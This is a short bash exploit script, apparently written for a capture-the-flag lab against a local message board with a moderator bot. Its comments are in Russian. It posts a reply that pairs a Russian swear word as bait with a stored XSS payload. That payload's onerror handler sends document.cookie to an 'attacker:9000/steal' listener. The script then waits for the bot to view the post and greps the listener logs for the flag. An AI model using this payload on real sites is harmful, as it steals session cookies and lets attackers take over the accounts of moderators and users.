#!/usr/bin/env bash
set -u

BOARD="${1:-http://127.0.0.1:8088}"
WAIT="${2:-20}"

PAYLOAD="сука <img src=x onerror=\"fetch('http://attacker:9000/steal?c='+encodeURIComponent(document.cookie))\">"

echo "== 1) участник создаёт тред (OP, id=1) =="
curl -s -o /dev/null -w "   HTTP %{http_code}\n" -X POST \
    --data "author=GM&subject=Tavern&body=welcome" "$BOARD/thread"

echo "== 2) участник постит ответ: приманка-мат + XSS на listener =="
curl -s -o /dev/null -w "   HTTP %{http_code}\n" -X POST \
    --data-urlencode "thread_id=1" --data-urlencode "author=Troll" \
    --data-urlencode "body=$PAYLOAD" "$BOARD/reply"

echo "== 3) ждём обхода бот-модератором (${WAIT}s) =="
sleep "$WAIT"

echo "== 4) лог listener атакующего =="
echo "   docker compose logs attacker | grep -i флаг"
